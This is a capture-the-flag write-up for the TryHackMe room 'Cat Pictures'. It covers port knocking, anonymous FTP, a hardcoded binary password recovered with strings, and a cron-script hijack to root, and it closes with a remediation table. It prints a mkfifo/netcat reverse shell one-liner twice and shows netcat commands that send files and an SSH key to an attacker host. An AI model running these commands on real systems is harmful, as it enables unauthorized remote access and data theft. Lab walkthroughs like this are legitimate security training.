# TryHackMe — Cat Pictures

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux
**Skills:** phpBB forum enumeration, port knocking, anonymous FTP, restricted/internal shell escape via reverse shell, binary string extraction for password recovery, SSH key retrieval over netcat, cron job hijacking

> This writeup redacts/partially masks flag values, keeping the method visible without handing over the room's answers directly.

## Summary

Cat Pictures is an easy-rated Linux room with a memorably indirect path to initial access. A phpBB forum post hints at "knocking," which turns out to be a literal **port knocking** sequence that unlocks an otherwise-filtered FTP port. FTP in turn leaks a password for a separate, custom internal shell service. That shell is deliberately restricted, requiring an escape via a reverse shell before a password-protected binary (`runme`) can be executed properly — its password recoverable by simply reading the binary's embedded strings. Running it correctly delivers an SSH private key, and a final cron job hijack provides root.

## Enumeration

### Nmap

```
21/tcp   filtered ftp
22/tcp   open     ssh
8080/tcp open     http  (phpBB forum)
```

### phpBB Forum — The "Knock Knock" Hint

Browsing the forum (themed around posting cat pictures) revealed a post containing what first appears to be a riddle:

```
Knock knock! Magic numbers: 1111, 2222, 3333, 4444
```

This is a classic **port knocking** configuration hint: a firewall rule (via `knockd` or equivalent) that only opens a specified port once a precise sequence of connection attempts to other, otherwise-closed ports is observed — a lightweight, obscurity-based access control mechanism.

### Performing the Port Knock

```bash
knock <target-ip> 1111 2222 3333 4444
```

Re-scanning the target afterward showed **port 21 (FTP)** had transitioned from filtered to open.

### Anonymous FTP

```bash
ftp <target-ip>
# Name: anonymous
```

A file, `note.txt`, was present:

```
Connect to port 4420, the password is sardinethecat.
- catlover
```

This revealed both a target port for a **custom internal shell service** and its password, along with the username `catlover`.

## Initial Access

### Connecting to the Internal Shell Service

```bash
nc <target-ip> 4420
# password: sardinethecat
```

This dropped into a heavily restricted shell environment. Browsing revealed a binary, **`runme`**, in `catlover`'s home directory — but attempting to run it directly within this restricted shell failed, with the binary itself reporting it required a "regular" terminal/shell to function correctly.

### Escaping the Restricted Shell

A standard reverse shell payload was used to break out into a full, unrestricted shell on the attacker machine:

```bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <attacker-ip> <port> > /tmp/f
```

With a listener running on the attacker side (`nc -nlvp <port>`), this provided a proper interactive shell.

### Recovering `runme`'s Password

With a working shell, `runme` still required a password unknown at this point. Rather than brute-forcing it, the binary itself was transferred to the attacker machine for static analysis:

```bash
# victim
nc <attacker-ip> <port> < /home/catlover/runme
# attacker
nc -nlvp <port> > runme
```

Running `strings` (or disassembling in a tool like Binary Ninja/Ghidra) against the downloaded binary revealed the password embedded directly in plaintext within the compiled code:

```bash
strings runme
```

```
rebecca
```

### Retrieving the SSH Key

Running `runme` again on the target, this time with the correct password, triggered the binary's intended behavior — generating and queuing an SSH private key for transfer:

```
Please enter your password: rebecca
Welcome, catlover! SSH key transfer queued!
```

The resulting `id_rsa` file (now present in `catlover`'s home directory) was transferred the same way as the binary:

```bash
nc <attacker-ip> <port> < /home/catlover/id_rsa
```

### SSH Access

```bash
chmod 600 id_rsa
ssh -i id_rsa catlover@<target-ip>
```

This provided a proper shell as **`catlover`**, and the first flag was retrieved.

## Privilege Escalation

Browsing `/opt` revealed a script, `clean.sh`, running on a cron schedule. Checking its permissions confirmed it was writable by `catlover`. Its contents were replaced with a reverse shell payload:

```bash
cat > /opt/clean.sh << 'EOF'
#!/bin/bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <attacker-ip> <port> > /tmp/f
EOF
```

With a listener running, waiting for the cron job's next scheduled execution (running the script as root) returned a fully privileged shell. The root flag was retrieved, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| Credentials/hints posted on a public forum | A forum post disclosed the port knocking sequence and an internal shell's connection details | Never post security-relevant hints or credentials in user-facing application content |
| Port knocking as the sole access control | FTP access relied entirely on a fixed, unauthenticated knock sequence, which — once known — grants access to anyone | Port knocking is obscurity, not authentication; pair it with genuine authentication controls, and never treat it as a substitute for proper access control |
| Anonymous FTP exposing credentials | `note.txt` disclosed a password for a separate service in plaintext | Disable anonymous FTP; never store credentials in files accessible without authentication |
| Hardcoded password in a compiled binary | `runme`'s password was embedded in plaintext within the executable, trivially recoverable via `strings` | Never hardcode secrets in compiled binaries; if client-side verification is truly necessary, use strong cryptographic methods rather than embedded plaintext comparisons |
| Writable, cron-scheduled script | `clean.sh` ran as root on a schedule but was writable by a lower-privileged user | Apply strict file permissions on any script executed by a privileged cron job |

## Tools Used

- `nmap` — port/service scanning
- Web browser — phpBB forum enumeration
- `knock` — port knocking sequence delivery
- `ftp` — anonymous FTP enumeration
- `netcat` — internal shell access, reverse shell escape, and file transfer
- `strings` / Binary Ninja — static binary analysis for password recovery
- `ssh` — key-based remote access
